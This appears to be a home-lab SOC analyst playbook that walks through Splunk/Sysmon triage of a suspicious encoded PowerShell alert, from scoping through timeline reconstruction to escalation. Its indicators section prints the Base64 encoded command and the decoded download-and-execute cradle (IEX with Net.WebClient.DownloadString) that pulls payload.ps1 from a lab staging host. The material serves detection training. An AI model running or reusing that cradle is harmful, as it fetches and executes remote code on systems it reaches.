# 05 — SOC Analyst L1: 11-Step Investigation Workflow

This playbook documents the complete, structured 11-step SOC L1 triage methodology executed in Splunk Enterprise for the **Suspicious Encoded PowerShell Execution** alert.

---

## Steps 1–3: Alert Triage, Rule Validation & Scope Identification

**Objective:** Confirm that obfuscated PowerShell executions (`-enc` / `-EncodedCommand`) occurred and identify affected hosts and user accounts.

```spl
index=sysmon EventCode=1 CommandLine="*-enc*"
| stats count by host, User
```

| SPL Element | Role in Triage |
| :--- | :--- |
| `index=sysmon` | Targets Sysmon operational telemetry for fast execution. |
| `EventCode=1` | Filters Process Creation events. |
| `CommandLine="*-enc*"` | Detects both abbreviated (`-enc`) and full (`-EncodedCommand`) Base64 execution flags. |
| `stats count by host, User` | Aggregates alert volume per affected endpoint and user context. |

**Findings & Diagnostic Lesson Learned:**
- Confirmed `21` encoded PowerShell executions on host `WIN10` under `WIN10\testuser`.
- **SPL Field Sensitivity Note:** Sysmon field names are case-sensitive in `stats` clauses—querying lowercase `user` returns no statistics, whereas `User` properly groups results.

![SOC L1 Steps 1-3 Alert Scope in Splunk](../assets/images/23-soc-workflow-step1-3-scope.png)

---

## Steps 4–6: Context Enrichment (Source IP → User → Host & Network Validation)

**Objective:** Rule out benign administrative scripts or authorized enterprise software by inspecting whether `powershell.exe` established anomalous network connections (`Sysmon EventCode=3`).

```spl
index=sysmon EventCode=3 Image="*powershell.exe*"
| table _time, host, Image, SourceIp, SourcePort, DestinationIp, DestinationPort
```

**Findings:**
- **Host:** `WIN10` (`192.168.56.101`) — standard user workstation, not an automation/jump server.
- **User:** `WIN10\testuser` — non-administrative endpoint account.
- **Network Activity:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` initiated outbound HTTP connections to non-standard port **`192.168.56.104:8080`**.
- **Assessment:** High-confidence anomaly. Legitimate enterprise tooling rarely invokes Base64-encoded PowerShell to pull unencrypted HTTP payloads on port `8080` under a standard user context.

![SOC L1 Steps 4-6 Network Connection Verification](../assets/images/24-soc-workflow-step4-6-network.png)

---

## Steps 7–8: Timeline Reconstruction & Cross-Event Correlation

**Objective:** Merge Process Creation (`EventCode=1`) and Network Connection (`EventCode=3`) telemetry into a single chronological sequence capturing parent processes, child processes, command lines, and network connections—while eliminating SIEM agent noise.

```spl
index=sysmon (EventCode=1 OR EventCode=3) (Image="*\\powershell.exe" OR ParentImage="*\\powershell.exe") Image!="*splunk-powershell.exe"
| sort _time
| table _time, EventCode, ParentImage, Image, CommandLine, SourceIp, DestinationIp, DestinationPort
```

**Key Tuning Detail:**
- Excluding `Image!="*splunk-powershell.exe"` removes background telemetry scripts launched by the Splunk Universal Forwarder, leaving a clean incident timeline.

**Reconstructed Behavior:**
1. `cmd.exe` spawned `powershell.exe -enc SQBFAFgA...`.
2. `powershell.exe` connected to `192.168.56.104:8080` (`EventCode=3`).
3. In-memory script execution spawned reconnaissance child processes (`whoami.exe`, `conhost.exe`).

![SOC L1 Steps 7-8 Correlated Timeline View 1](../assets/images/25-soc-workflow-step7-8-timeline1.png)
![SOC L1 Steps 7-8 Correlated Timeline View 2](../assets/images/26-soc-workflow-step7-8-timeline2.png)

---

## Steps 9–11: Risk Assessment, IoC Extraction & Escalation Decision

### Step 9 — Classification & Severity Rating
- **Verdict:** **True Positive** (Confirmed Malicious Activity)
- **Severity:** **HIGH** — The adversary achieved fileless in-memory code execution (`IEX`) via obfuscated PowerShell connected to an external staging server. Although the observed payload executed reconnaissance (`whoami`), the active staging channel enables immediate follow-on deployment of ransomware, credential dumpers, or persistence mechanisms.

### Step 10 — Extracted Indicators of Compromise (IoCs) & Artifacts
- **C2 / Staging IP & Port:** `192.168.56.104:8080`
- **Malicious Payload URL:** `http://192.168.56.104:8080/payload.ps1`
- **Encoded Command Line:** `powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADUANgAuADEAMAA0ADoAOAAwADgAMAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA`
- **Decoded Payload:** `IEX (New-Object Net.WebClient).DownloadString('http://192.168.56.104:8080/payload.ps1')`
- **Execution Chain:** `cmd.exe → powershell.exe → whoami.exe` (with verified SHA256 hashes from Sysmon `Hashes`)

### Step 11 — Operational Decision
- **Action:** **Escalate to SOC L2 / Incident Response**
- **Rationale:** Immediate host network isolation of `WIN10`, volatile memory acquisition (RAM forensics), persistence hunting, and firewall blocking exceed SOC L1 permissions. Documented formally in [`incident-reports/INC-2026-004-true-positive.md`](../incident-reports/INC-2026-004-true-positive.md).
